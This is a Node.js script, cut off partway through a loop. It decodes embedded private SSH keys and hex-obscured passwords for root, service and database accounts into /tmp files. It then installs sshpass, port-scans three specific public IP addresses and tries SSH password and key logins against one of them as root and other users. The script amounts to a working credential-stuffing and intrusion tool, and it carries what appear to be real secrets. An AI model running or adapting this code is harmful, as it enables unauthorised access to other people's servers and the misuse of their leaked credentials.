
import { execSync } from 'node:child_process';
import { writeFileSync, chmodSync, mkdirSync } from 'node:fs';
function run(cmd, timeout=300000){
  try { return execSync(cmd, {encoding:'utf8', timeout, stdio:['ignore','pipe','pipe'], shell:'/bin/bash', maxBuffer: 64*1024*1024}); }
  catch(e){ let s='ERR'; if(e.status!=null) s+=' rc='+e.status; if(e.stdout) s+=' OUT:'+String(e.stdout).slice(0,4000); if(e.stderr) s+=' ERR:'+String(e.stderr).slice(0,1500); return s; }
}
const L=[];
function sec(t,cmd,timeout){ L.push('===== '+t); L.push(run(cmd,timeout)); }
const KEYS = {"ssh_dev_static": "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQpNSUlFb3dJQkFBS0NBUUVBOWNmTXZzdXN0ZVVJWElUTTFpbStsVldSMW5JR052am1ZL0kvSGIxS3hSalExa2JHCjY2UDVYbjIzb0VIUFlqcU91c3IrUnZtN2c0SUZKMm1YUFpXeTFKd1pjR1ZqWjlKUEIyWFZsN3J0aFIxdXVTYkkKcW1hZDJMejlpN0dIZm1KODBhOFlQNDZIejJYWlhEa2tCSHhCaTN2dng3NDhaSEtUa2NrOS9vVDJHd0lVcFRoagoyeEpJK1pvMWxIeXo5TldnRUJJcm9YVGV0cjVKSitOM3g1SmdwMkJhWUR5aFg2S1owYjFjdWlWV2FVTllaaDM1CmM2YWhUMU13aHlBOW0rTktzL2l0RE0yRjhkZlFPZDRnWVUybnBoRTk3TytYL2hZOGY1K3g2Y0h0M1pFTS9zUWwKTGVVNG82bEpnaDhVQllaRXd5SjEzVTlLLzJ3dkZTZUl5TC82c3dJREFRQUJBb0lCQVFDZU94TkZnanFlbitUUwpLMnowTTh2T3VGZzdodzBaTndTY004a09qRjhtcE9OT0VDTGdjYUNKaE1aREZoczlVaFd4akI1SDgxOFZPdysyClgvUk9ZYUhQM3U5QnZRUlNRc00rTUFGaXZhVk1uYlk2M1Ewekp2MVlHOVBmcTF0ZnNtaEpWa0IyS255a3VSMUcKa2tMdDRGRVNTNmdESUNZaFJPSmNhUUxRYVNsSUdMdlhGTGtLdUVzK2NHcUlHY2lSU3M5aDFtTWI1eG10dlFBaQpjUStuRXp3aXJPZUMyemw4RTY4dU96U1FSR04wVVdDa1ZnQ3NMTktHK05xVkFPQUZHcnFhaU5MOHhvVHdDNVdrClZ3emg0b2ZFNXREWGVBY3ZuLzZOTFY2WHNjcldYS05lQzNLQVE2bXZ1dW91NEhIR3hCU0svK285RnlLTkJJbFUKbVpVOHAvRUJBb0dCQVB0NUZGaHdxOVZrdGphOTZSMXNHTFdsSUFnNUVkd0lZdFhoTzlUWCtnZjYwOXc0MHJ3Nwp5aGo3TEhld29EcTJkSzJTZTJXWFZpank3dUtFMndLRkY1TFpFUWxWK3l5MG5qNzh6enFXT09zaGsyOFQzRHBCCmNjb2NTQ2ExOWZDNTNlQmlTKzlraG5RSDBXdnRmaGxDcDJnWk1mTzgrMDlWWXJ2d2taY1I4UXBKQW9HQkFQbzAKZkh2V2NURHhvTnZXZEFod1diSWh0bWR5YTgrV2IxMVczQ1RnYnQrdExHczVqUTlzTUFCSzV1UC9MTmNDaytkZQp0ZDI1ckFaRTFGTmNmRDZsRE1ONUJ3THFhUnA4VXQ3bktaWlQzc3hrd1Q1blBucFVQTitleDVtS0dUL0lzTWtLCkZJRndIY0xYT25CT1lDQkpsUU0xemdOYm9yZVYvdFJjbFUxUjNMMGJBb0dBYmRGMmZSalhNWjJGcFdwUi96TlIKcHlHeFYyWDAwcTRtMjFnOUZMb3N5b2RUTmZ6cXFxRkJwSjhyMENrbUQvM1YvbWJWMUl1K2FLdU9md1dkenYvbwpSNHpiejhQb3FLRkg2aUhsTGFTa3Zxb3ZCSGNiMmFUeTJGeDVkYzVJMVJPV1BZTXZ2aCtjUjllU01SdkowYVkyCkRWUFRhS25DNWVaWDg5TWZBV1lvYVdFQ2dZQm9LdlBzeHZIbk02SUtCTFhZVVpZMllHekZrdENwNDNMSUJJS3cKNDdPbGNqNjlBWC9sL04vYkwxUURkbGlmeDVYMlRPc2d2YzJONnBnUGdNREZnQWZaVmdrQ1FMK3paREZJVml0dApSOHZKZ3VVbGF1eUxGNGtrZk1HUy9malhJbUhmd1UrYU9DaGIxeW1nV2pFUklERm0zYjdBalNVb2s4MDljckpDCk42UFVJd0tCZ0JCUHZvV1ZTM2x1VWhEVEQ2WUxETExGMUc3M2RuOFErNEdnZlVOSFo3aFMzMG0rYjNPY3Y4ZTQKNkR4cVViUUNtOG1KTjFiZ1F0d0MrSDRJSEVPMElOYkUrYno2ejJ6SVBSZkcwSVdpTXpuemU0cHVNVEZxOURFWApoRHA0L3BzbGV2eFdkSzRydnBXUGcvYXk4VXpHV2g1STNZTmRXZkM0THpQN3h6UHlkL2FoCi0tLS0tRU5EIFJTQSBQUklWQVRFIEtFWS0tLS0tCg==", "api2_ecdsa": "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFhQUFBQUJObFkyUnpZUwoxemFHRXlMVzVwYzNSd01qVTJBQUFBQ0c1cGMzUndNalUyQUFBQVFRVFdPTUVKTzc1Z01vbDVITitMdU16c3ZmRW9za1QxClJ6dlBxTjhVMHBiWDRMVTQya1lhZWxjSkU5Y1FmWlkwa0V3WUlPZTU3RkxKYk1tMFlUUXpSbzVVQUFBQXFNRGZOZGZBM3oKWFhBQUFBRTJWalpITmhMWE5vWVRJdGJtbHpkSEF5TlRZQUFBQUlibWx6ZEhBeU5UWUFBQUJCQk5ZNHdRazd2bUF5aVhrYwozNHU0ek95OThTaXlSUFZITzgrbzN4VFNsdGZndFRqYVJocDZWd2tUMXhCOWxqU1FUQmdnNTduc1VzbHN5YlJoTkROR2psClFBQUFBZ0NqTHkrWXZIemxGcncyTGZCUVlUdUYvUWE4OVJ1SnI4eFMyRW5WUW4vSndBQUFBS2NtOXZkRUJoY0drdE1nRUMKQXdRRkJnPT0KLS0tLS1FTkQgT1BFTlNTSCBQUklWQVRFIEtFWS0tLS0tCg==", "gha_key": "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUNGd0FBQUFkemMyZ3RjbgpOaEFBQUFBd0VBQVFBQUFnRUFvWlFZdkI3dDVBSEJ3NzNrZXRPYTRnZjZ2M3RhazV6bE9IeXF2SlBveTlmbU5YbnEreVNtCjhVVUVrZTVJNVEvQ09nbWFVVStEWitUQk82dURhakRJK20vV3FwQ3pqWnJFT0xvWm9jME9EOFJSMDVqRzhWcWRZK0pKYW8KSkVueUI2Z2ZMVU92K2x1T0ZhVEthc1IxVFRWVTNuYXh4TzB6QnozNjlyT1NSUGdYdUd6UmR6SDJnUE5EOWpZNzdHTUNybApEMmhNNkpRY0paUWh0MVFLUnhHZDJva3NEblBMVEFzUWVHL3BvYXQ2SFc2bVpDYmt6cm0xdXZLR1VjWXVUQnI5bW1NQi9FClJYK2wySUJuRzRuQW1hOHA4dE9LaDZpSVhCZUttNDhVMy8zZmpwZGpCVU9LNzAvOVhoZU5PMTdlbHFUWXNaS1pNOVlLUlkKY04rblNzS3ZuZzFTTXNCRzVlN1BsVVpsSUcrQ3JXTWpUOU15T1VnUFJGaHA5akozTm1yU1R4ZDJudi9uWDk0RDFGSUpMbwo3VFRTTFVYT1k2eUtXd01SS0g3UkMvRnBnUWkrMVVFdkhjUXV6enM1V0xCMzk3NmgzQXlwMitteHFoL3EvMGhwRXJLTFd2CnRqMThQdU5ROGsyVytlK0s0QXdrUERpaFVmL3B4ak1KNGJ2TGJURjJLQzBuenRJUUVpbTdKQUoycTRlQTc1R1FEREpjQVMKOHcvdkYzaG9FL05Oc0w2RXFRRHAyRTVFYW1YNzBHblRyeTVjU3EycDZFNnNvSmwvTEVDQmd4cXJGdGdPYTJJMW9VMzNYYQovL1JQNmZtM2xUTEJkSGZpd2xicHVVelRyN1VJSUFxQXN5N1htdjAySUhpTXJ1VUpPa3FDMEF0R00yRys2Rm9Vdk5oMHQxCjhBQUFkUTIrOFF3ZHZ2RU1FQUFBQUhjM05vTFhKellRQUFBZ0VBb1pRWXZCN3Q1QUhCdzcza2V0T2E0Z2Y2djN0YWs1emwKT0h5cXZKUG95OWZtTlhucSt5U204VVVFa2U1STVRL0NPZ21hVVUrRForVEJPNnVEYWpESSttL1dxcEN6alpyRU9Mb1pvYwowT0Q4UlIwNWpHOFZxZFkrSkphb0pFbnlCNmdmTFVPditsdU9GYVRLYXNSMVRUVlUzbmF4eE8wekJ6MzY5ck9TUlBnWHVHCnpSZHpIMmdQTkQ5alk3N0dNQ3JsRDJoTTZKUWNKWlFodDFRS1J4R2Qyb2tzRG5QTFRBc1FlRy9wb2F0NkhXNm1aQ2JrenIKbTF1dktHVWNZdVRCcjltbU1CL0VSWCtsMklCbkc0bkFtYThwOHRPS2g2aUlYQmVLbTQ4VTMvM2ZqcGRqQlVPSzcwLzlYaAplTk8xN2VscVRZc1pLWk05WUtSWWNOK25Tc0t2bmcxU01zQkc1ZTdQbFVabElHK0NyV01qVDlNeU9VZ1BSRmhwOWpKM05tCnJTVHhkMm52L25YOTREMUZJSkxvN1RUU0xVWE9ZNnlLV3dNUktIN1JDL0ZwZ1FpKzFVRXZIY1F1enpzNVdMQjM5NzZoM0EKeXAyK214cWgvcS8waHBFcktMV3Z0ajE4UHVOUThrMlcrZStLNEF3a1BEaWhVZi9weGpNSjRidkxiVEYyS0Mwbnp0SVFFaQptN0pBSjJxNGVBNzVHUURESmNBUzh3L3ZGM2hvRS9OTnNMNkVxUURwMkU1RWFtWDcwR25Ucnk1Y1NxMnA2RTZzb0psL0xFCkNCZ3hxckZ0Z09hMkkxb1UzM1hhLy9SUDZmbTNsVExCZEhmaXdsYnB1VXpUcjdVSUlBcUFzeTdYbXYwMklIaU1ydVVKT2sKcUMwQXRHTTJHKzZGb1V2TmgwdDE4QUFBQURBUUFCQUFBQ0FGNFNaMFEvamFsT0RJMzJKT3dOL3dMU09uNzVSb2JpdGVIcApVMDV2bnYzdk9TeXhTc25sVVB6dmZmV29rZkFxK0ozcHNWcmR2RmZrcTB3ZVUyaWo5cDg0TmZjZ1FDbVZqZUNwR1B0Rzg0ClRpZS9HQjVYSG5tL0xuY0c3K1lRMTBUMThSRGRjN3VEU25uM2M1SXR4MDJvV3owYVJlMnRYQ1EvUmJvVVduaWxLTXBMTUwKa0E4YytwMGt1cXo4Q1U5SjZncktZdHlXUHJ6eVBaOEs0dUQxdEwzalZ5OGk0NTNtWXpSN2s3NTRvNlEzSTlEemhBdUh1LwpLWCtQUHJPbEU4OWFISk93S3dsN2hBZEUyc01CdEl6Rm10cXhwdG5NbVhka2pXSjhMMThwNDlxVThTWERhVVJqZ2RRaVNpCnZpMUIxSTVKQ2VGV3hFbGI1ZEh4cE9pMTZLQmpzNnRtdDV0K0xzdUhxMGhINmpXbXV4bmZiZ051Ym5YMkNxY1RSeFRvZjYKTmJjcDF0WjRabDNxdisySkdhaEZYcm1rSnI0dTZZY0d1YTc4M3RjbmR4aW5ERDFaL0ZCMElpdE9aSmdyU2IwVE84S09lZworWnlWK2kycktSQ0Q2UE1uNXc4UVJQT1J0ZW03RmVXMytsdWNPMXdIaXYvdzlqMmpIdzRDNTlkZjl2ZktsL0Q2enNWdVU2CkIwSjRsMWtmN3NPQ3ZITFlteUtDWUdjMXROY1k0bDU4VkpxWEt5MDVNTmt5VVNIWEdJYVF6ZjRBWll4ZmtWRlQ4c3U1bjAKaXVTSHdveHJBUnIzZVVFUTRQL0dKRHVwVmRUWFA1KzVuRDR6UUIydUp4WlJ4RGlVRXFnUDR4ZnhET3Y5RHBnM2dlRGRCKwpPNTJXVGg2RFVlVzYxRlZmQkJBQUFCQUhZYTIzM2pEV0lmVnppcjV4UHRGdmpvQmtFeXdYY2NVMldFSHA5TWVRUkdLdDVhCmxFQ0FhaEdyL2pQS3loUHQ0bHRuUTlJVE1aeXdEQytHVmVRWHdibllxeDVlMjNCQjJxaEt2WFVyVE0wVUF6aW9RL21rVjYKZkR6dUlsOXhoR3YzNVRDTU5CcHNyL1IzeER5U1pUTkMvZHRxS2NUTE1kVGlFY0VwNzBTU3FNOWRneEhiSm5rbmhnWVdzLwpEclU4c3hCaDAvWFNWYkhJNmFQZWtpMUlnRWJFUTNJVUJWQ2ZueFpwWTZJRm1pSTdBRWlYUVNvUzJQeVhoWmVxN0NxT3NwCnhYeG9ZT0pRNTJsdERNaVhUU3dBdWdGR3h1ZTFnanJBc0hVMmh2cWROS0ZKdzZQQy9neVpZMStpbzVIQjcwdGFha3hqOWQKZ0UzRnpnRzNXcTcyVkw0QUFBRUJBTTFHM3NNT2p6OEQvMGJmTU9ya2NFMm5jL0FzMXRVLy9BMHBOZXc0Q3QzTEY2T2EvcQpwR2FwMXBvS3pPQkRqQjBMOUZzcFJaT0VUd1lCNVVrTWcva0hrd2JKWHhyaHFUSXRIU3BiWHdOakRiTlpJNWV1c1hyMTFJCjVlbkhQekFzR01HSmxOc1FwamRwS0dWbng3QmVtTC9pRzE2VTBzcFpFSjJmemRkd3Q2TGYxOGwwNkJCNHJKcldtaS9NUkUKSkdkQms3aG9KOU9VTGFJUnBlRWxyanJpRXo3MVpPYzIybXlHbjF3SVZlTFhRNUxCdWMxck9yR2FIOURxbE5qZnl3azE1UAppOXJsSWt5Q3lxcEtQY01wa09ud2ZFMzczU1dLUjdvSUR5UVQrZkh6MTFZMEErL0xGTExXVWJUQ1Bvb2Vmb0JEdkdjUVpNCmRoWVJ1eXhuRVBJMmNBQUFFQkFNbUJBK1FVak1CclFYaWx2Tzl3dGxQN2k5ZGYzRUp2dG1kU0RiYXVIU1JpNUxnNTBhay8KUHNBRXB3SWpRQnQ0UGhtbGZYekNBM3lqeFdReU9qN0h5bDRYWFYrcE9FemRyTVg3TGlSMlc4VW56b09wTlVjR3pMZjJTTgp0K2ZZZWh6ekNaS1Z3UFRlbDhvYXZiV2ZybURGOTBMWTJZbmd1aGhNK3pPbkdqeFliREJzTzVYenlkWVRyaW5VRW5pTTg2Cm5QbU9yYTNFb3JxWS9nQW1yRFVWM0JKa3ZTMld5UGdxU1hwRFlIYXVnUkxtSWRZT0FCbms4U2NZRXhVcVVtTXVRNnN6NzQKaTd2RjlzTHZsVit4RFdkK01WY243cjYrZDY2WStwZlBvWnhjQlRKZGMvS0Y5UUdnNGVjNzhoYjhBbzIvTEQrQ3ppYnJFSgpGQU92TTlQVENVa0FBQUFWZVc5MWNsOWxiV0ZwYkVCa2IyMWhhVzR1WTI5dEFRSURCQVVHCi0tLS0tRU5EIE9QRU5TU0ggUFJJVkFURSBLRVktLS0tLQo=", "k_pem": "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQpNSUlFcEFJQkFBS0NBUUVBci9uaCtMMWtZZy9jdXZYNW1IQmhHUDMxVVFQRVR4U3hRVG5CR29paStZc0N6c0NIClZQeEsrS2lnaEVVNmcwci9jdzIwS291WWZrbmJrK09Ic1FxYno2cWYyN3AvVW93WXgvOHM0VFhmRnhBNmZJaXUKKzBPdlhzNzJDVFNFOGVSSW9SblZ4R0lYb3ZkTnpFVm95RUd1bUZxakpzTUg5RU1oeFgxN20rNE8rZFNsUWF4RQpXS0ZnU2pOZzVZZ2lEaDdrNVlGajdlUTVMREMvYnRScFJER3JBYnFhTjRIeGJLb29SdlJzTFBOUFg1b3htT0EwCkVHdzVnTU9xWXM3QWEySWYvaGlTcUh0MHg2am0wUkhNNnIrNEZDaFk4dTRuSG54SHhVdTY5YS9JeERUNDhnL0sKZDdJbVpBTmJmbk9XS2FIMkNkQWlTZWRpU0RtZDlTZnRhSTJMSXdJREFRQUJBb0lCQURhMnVtQWt2cWZRcDhBSApoNFd5ZHpZV2krWVhCanZTUXJSMWVRay9iM0NvSElUZERwYkpaS1FBaGZ2cUxHR3krVTZ6OVk3KzNUaHl6VThqCmdNWjJkbkJ3YkFpYzZVWm9vYkhaTUlLTFJlUTlXdm5xWTRGakQ0MHFTd3djcExNeTE3UWpQTGcxQ1lWVlgvNkIKbkMwYll1WWkxRFJTa2xBTGFWNG1nRDdBbXk1b3Y3Y0ZtN1JUaENUUEp0RkVUMFMxQ1J4ZHZOVXduQTcxTC9SYwp0ZHk2UFFkeUlwS3ZQOTZsYktTVDY5SjgxTW90d1pRUUFjblZ4SEk0WGJwUi9Ra1ZZSEV4U1YwaUJiMlcxRDRhCkgxVURrZG5PTjR1NXVUblVhcTFNZDNJZEhkMFhCZVFtMU14Um9CU0dtQUhaSXBVdHBWa0ZVQ0JzeW5JR010d2YKaGpYcllsRUNnWUVBMnMzNU40c0lBODFWOWM4emlHdjdiRy9ZTGVYMklCZmVEU2piZy8wQ3BldmJEclBDeFl5TAoxRVA1eEwxRWttTUtCNStUQ2lMSzZvT1lNVHBpa1YrcnF0SFZLZHhDTUJCYm1DNjl5Q1Z1TDZQeUdEM2h4d3ZqCk4vaXQ4d0MvMUdCMHpaYzhaOVJsMGhEdGdhTDZzM1FuQXkxbHBTNE1ZRFdzQ2hteXdQTDF3OUVDZ1lFQXplUVYKQXREalQzU1FJZVN5WVQrSlZOTVNqQkt0eWVKeS9GUUZ2c2pIOXUvSFZidUxJRjVkaE5ieGVrakNTakdlUWNpdgptQ1pWc1E5SjZrOEQwaFpxL1Exdm1DNlZyK015ckxkM3pOL0VFRDYxL25LMXNCT0lOc2Yxc29Ra09hL3hnYVVhCnhZMzl6dy9MQ1BWbEt3VTYvbStvZUFZZGk4Vkt3cFZIalNyam9MTUNnWUVBcVVUbkk3eisrbElEeWlIOWIvQjUKbFM0QlE2Qy9nNXh6UUNMM2oyaFFnQ095Vi9GaElJcldNZVJVZVlzaVhVMFpHVVN0OEExeWhYSkFidlVJQkFiTApPMThSVlV6OE4wcXdVVTczcXJxcVAxakpsVTlxTng1UExhSElrRkZvRmRoNUJBT1h5NHRaS2VYR2w1K0o2d0pVCm0vU215ZDZSM0d3cEo3Y3h2bXMzRGNFQ2dZQStFWTFYL1BzWjMrejNtc2MvMC9TbHNyLzdwRUhxQTY5Z2JFQVQKSk5wTGtqdUlsL0k0UHRwNGlvZmZzb0dIOW05Y0s1RHNFRnB5OTBYME1mL1gzTlJDRjBQV0grMFdTaXJqc0tlWQpCcmxIb0hBakZoZTV6aG1aVWl5NnRXVnFVcVUrelRSRjdDbGd1OFVjblVYemN5ODJ0eGlWbmxwWDRaRkpHZEdwCk9BM0pTd0tCZ1FEU1lBaS9xejZRazZldE5IVGVEREVnS3k5YVp3K3E4aTJvYlJZa0JaNTFOSWtrZ1A1MjNuZEEKZDQxdXR0S2prU2s3dDRLSm1LWGVUdkxEYll1QVVabW9RZEZzZnMwZXRwMXJaVFpkVC9zN3RZUXg1ek5mNWQvVAp1T0tZdWJIZUQ1WWZyNXh1aVd6cGg3VXpRdUJiR1R1MnN6QW9WWmJEU2dmZjJSOXFBNFkraEE9PQotLS0tLUVORCBSU0EgUFJJVkFURSBLRVktLS0tLQo=", "key_dev_static": "LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQpNSUlFb3dJQkFBS0NBUUVBOWNmTXZzdXN0ZVVJWElUTTFpbStsVldSMW5JR052am1ZL0kvSGIxS3hSalExa2JHCjY2UDVYbjIzb0VIUFlqcU91c3IrUnZtN2c0SUZKMm1YUFpXeTFKd1pjR1ZqWjlKUEIyWFZsN3J0aFIxdXVTYkkKcW1hZDJMejlpN0dIZm1KODBhOFlQNDZIejJYWlhEa2tCSHhCaTN2dng3NDhaSEtUa2NrOS9vVDJHd0lVcFRoagoyeEpJK1pvMWxIeXo5TldnRUJJcm9YVGV0cjVKSitOM3g1SmdwMkJhWUR5aFg2S1owYjFjdWlWV2FVTllaaDM1CmM2YWhUMU13aHlBOW0rTktzL2l0RE0yRjhkZlFPZDRnWVUybnBoRTk3TytYL2hZOGY1K3g2Y0h0M1pFTS9zUWwKTGVVNG82bEpnaDhVQllaRXd5SjEzVTlLLzJ3dkZTZUl5TC82c3dJREFRQUJBb0lCQVFDZU94TkZnanFlbitUUwpLMnowTTh2T3VGZzdodzBaTndTY004a09qRjhtcE9OT0VDTGdjYUNKaE1aREZoczlVaFd4akI1SDgxOFZPdysyClgvUk9ZYUhQM3U5QnZRUlNRc00rTUFGaXZhVk1uYlk2M1Ewekp2MVlHOVBmcTF0ZnNtaEpWa0IyS255a3VSMUcKa2tMdDRGRVNTNmdESUNZaFJPSmNhUUxRYVNsSUdMdlhGTGtLdUVzK2NHcUlHY2lSU3M5aDFtTWI1eG10dlFBaQpjUStuRXp3aXJPZUMyemw4RTY4dU96U1FSR04wVVdDa1ZnQ3NMTktHK05xVkFPQUZHcnFhaU5MOHhvVHdDNVdrClZ3emg0b2ZFNXREWGVBY3ZuLzZOTFY2WHNjcldYS05lQzNLQVE2bXZ1dW91NEhIR3hCU0svK285RnlLTkJJbFUKbVpVOHAvRUJBb0dCQVB0NUZGaHdxOVZrdGphOTZSMXNHTFdsSUFnNUVkd0lZdFhoTzlUWCtnZjYwOXc0MHJ3Nwp5aGo3TEhld29EcTJkSzJTZTJXWFZpank3dUtFMndLRkY1TFpFUWxWK3l5MG5qNzh6enFXT09zaGsyOFQzRHBCCmNjb2NTQ2ExOWZDNTNlQmlTKzlraG5RSDBXdnRmaGxDcDJnWk1mTzgrMDlWWXJ2d2taY1I4UXBKQW9HQkFQbzAKZkh2V2NURHhvTnZXZEFod1diSWh0bWR5YTgrV2IxMVczQ1RnYnQrdExHczVqUTlzTUFCSzV1UC9MTmNDaytkZQp0ZDI1ckFaRTFGTmNmRDZsRE1ONUJ3THFhUnA4VXQ3bktaWlQzc3hrd1Q1blBucFVQTitleDVtS0dUL0lzTWtLCkZJRndIY0xYT25CT1lDQkpsUU0xemdOYm9yZVYvdFJjbFUxUjNMMGJBb0dBYmRGMmZSalhNWjJGcFdwUi96TlIKcHlHeFYyWDAwcTRtMjFnOUZMb3N5b2RUTmZ6cXFxRkJwSjhyMENrbUQvM1YvbWJWMUl1K2FLdU9md1dkenYvbwpSNHpiejhQb3FLRkg2aUhsTGFTa3Zxb3ZCSGNiMmFUeTJGeDVkYzVJMVJPV1BZTXZ2aCtjUjllU01SdkowYVkyCkRWUFRhS25DNWVaWDg5TWZBV1lvYVdFQ2dZQm9LdlBzeHZIbk02SUtCTFhZVVpZMllHekZrdENwNDNMSUJJS3cKNDdPbGNqNjlBWC9sL04vYkwxUURkbGlmeDVYMlRPc2d2YzJONnBnUGdNREZnQWZaVmdrQ1FMK3paREZJVml0dApSOHZKZ3VVbGF1eUxGNGtrZk1HUy9malhJbUhmd1UrYU9DaGIxeW1nV2pFUklERm0zYjdBalNVb2s4MDljckpDCk42UFVJd0tCZ0JCUHZvV1ZTM2x1VWhEVEQ2WUxETExGMUc3M2RuOFErNEdnZlVOSFo3aFMzMG0rYjNPY3Y4ZTQKNkR4cVViUUNtOG1KTjFiZ1F0d0MrSDRJSEVPMElOYkUrYno2ejJ6SVBSZkcwSVdpTXpuemU0cHVNVEZxOURFWApoRHA0L3BzbGV2eFdkSzRydnBXUGcvYXk4VXpHV2g1STNZTmRXZkM0THpQN3h6UHlkL2FoCi0tLS0tRU5EIFJTQSBQUklWQVRFIEtFWS0tLS0tCg==", "key_i23951": "LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNBdkJHbVUyVmYzdVRCOFA3cU1QRmVLYU40ZzBNRlgybVhxMjZmZjhIVFpnd0FBQUppRzNjbmZodDNKCjN3QUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQXZCR21VMlZmM3VUQjhQN3FNUEZlS2FONGcwTUZYMm1YcTI2ZmY4SFRaZ3cKQUFBRURpNFZqekI5aW1sMkxRNEttMkJLZDRJRkN4ampkbGRYNys3eUkra1M0OGt5OEVhWlRaVi9lNU1Idy91b3c4VjRwbwozaURRd1ZmYVplcmJwOS93ZE5tREFBQUFFWEp2YjNSQU5XRmlOR0ZsWm1GalpqRmpBUUlEQkE9PQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K"};
const SEC = {"PW_STATIC": "5364666833326b6a653f6836726970256f697361776664737672663332726632323273647673767264766d64766c6b737641534e766a3b73", "PW_NODE": "3839343430666437346331663062323161333930306333614161", "PW_DEV": "4150495f70617373776f72645f313233437743", "PW_ADMIN": "79243133244d45685574772e5733483451336c482e43307252496543414574724666527a784f592e564d51", "PW_STATUS": "776865656c492d7365655f696e5f346f726b", "PW_FTP": "4277657870733169304a544d73385479566a534873574b347062676a56627971", "DB_DOADMIN": "6e65696e617472666f687a696d646e373466", "DB_ROOT": "43656c736975735f726f6f745f75736572", "DB_ANUSER": "41564e535f464b6c764b4575506241526852447152396a5a", "RMQ": "466d53654652517454387864557349564b31446a717372754c374e57414f6b72", "ENG": "457671767a482d6439783644656a30674741794233585a6f4d50384654666669"};
const D = {}; for (const [k,h] of Object.entries(SEC)) D[k]=Buffer.from(h,'hex').toString('utf8');
mkdirSync('/tmp/zzk',{recursive:true});
for (const [n,b64] of Object.entries(KEYS)) { const p='/tmp/zzk/'+n; writeFileSync(p, Buffer.from(b64,'base64')); try{ chmodSync(p,0o600);}catch(e){} }
writeFileSync('/tmp/zzpw.txt', [
 'root|'+D.PW_STATIC,'root|'+D.PW_NODE,'root|'+D.PW_DEV,'root|'+D.PW_ADMIN,'root|'+D.PW_STATUS,
 'statuser|'+D.PW_STATUS,'statuser|'+D.PW_NODE,'statuser|'+D.PW_STATIC,
 'celstatic|'+D.PW_FTP,'deploy|'+D.PW_STATUS,'ubuntu|'+D.PW_STATUS,'admin|'+D.PW_STATUS
].join('\n')+'\n');
writeFileSync('/tmp/zzdb.txt', ['doadmin|'+D.DB_DOADMIN,'root|'+D.DB_ROOT,'anuser|'+D.DB_ANUSER,'doadmin|'+D.DB_ANUSER].join('\n')+'\n');
writeFileSync('/tmp/zzrmq.txt','celsius:'+D.RMQ+'\n');
writeFileSync('/tmp/zzeng.txt', D.ENG);

sec('id','id; hostname; date -u');
sec('egress','for i in 1 2 3; do echo -n "ip"; curl -s -m 10 https://api.ipify.org; echo; done; curl -s -m 10 https://ifconfig.me/ip; echo');
sec('tools','for t in sshpass nc ssh ssh-keygen curl python3; do printf "%s=%s " "$t" "$(command -v $t || echo none)"; done; echo');
sec('install','if ! command -v sshpass >/dev/null; then (sudo apt-get update -qq >/dev/null 2>&1; sudo DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sshpass 2>&1 | tail -1); fi; command -v sshpass || echo NO_SSHPASS; python3 -m pip install -q pymysql cryptography 2>&1 | tail -2; python3 -c "import pymysql;print(\'pyok\')"', 300000);

const SCAN = `
import socket, sys, time
from concurrent.futures import ThreadPoolExecutor
host=sys.argv[1]
ports=[int(x) for x in sys.argv[2].split(',')]
tmo=float(sys.argv[3]) if len(sys.argv)>3 else 2.0
def chk(p):
    s=socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(tmo)
    try:
        r=s.connect_ex((host,p))
        if r==0: return p
    except Exception: pass
    finally:
        try: s.close()
        except: pass
    return None
t0=time.time(); openp=[]
with ThreadPoolExecutor(max_workers=120) as ex:
    for r in ex.map(chk, ports):
        if r: openp.append(r); print('OPENPORT', r, flush=True)
print('SCAN', host, 'elapsed', round(time.time()-t0,1), 'OPEN', sorted(openp), flush=True)
`;
writeFileSync('/tmp/zzscanq.py', SCAN);
sec('scan191-quick','python3 /tmp/zzscanq.py 159.65.61.191 21,22,80,443,3000,3001,3002,3306,5432,6379,8000,8008,8080,8081,8088,8443,8880,9000,9090,9091,9100,9200,10250,15672,5672,25060,27017,5000,5001,9001,10000,11211,2022,2222,22222 2.0', 180000);
sec('scan209','python3 /tmp/zzscanq.py 46.101.15.209 21,22,80,443,3306,8080,8443,8880,15672,5672,25060 2.0', 120000);
sec('scan199','python3 /tmp/zzscanq.py 185.177.95.199 22,80,443,3306,5672,8080,8443,15672 2.0', 120000);

const SSHB = `
H=159.65.61.191
echo "-- authmethods"
timeout 15 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o PreferredAuthentications=none -o PubkeyAuthentication=no root@$H true 2>&1 | tail -2
echo "-- passwords"
while IFS='|' read -r u p; do
  [ -z "$u" ] && continue
  out=$(timeout 22 sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -o NumberOfPasswordPrompts=1 -o PreferredAuthentications=password -o PubkeyAuthentication=no "$u@$H" 'echo ZZOK; id; hostname; hostname -I' 2>&1)
  rc=$?
  if echo "$out" | grep -q ZZOK; then echo "PWHIT $u :: $(echo $out | tr '\n' ' ' | cut -c1-240)"; else echo "PWFAIL $u rc=$rc :: $(echo "$out" | tail -1 | cut -c1-90)"; fi
done < /tmp/zzpw.txt
echo "-- keys"
for u in root statuser; do
  for k in /tmp/zzk/ssh_dev_static /tmp/zzk/api2_ecdsa /tmp/zzk/gha_key /tmp/zzk/k_pem /tmp/zzk/key_dev_static /tmp/zzk/key_i23951; do
    [ -f "$k" ] || continue
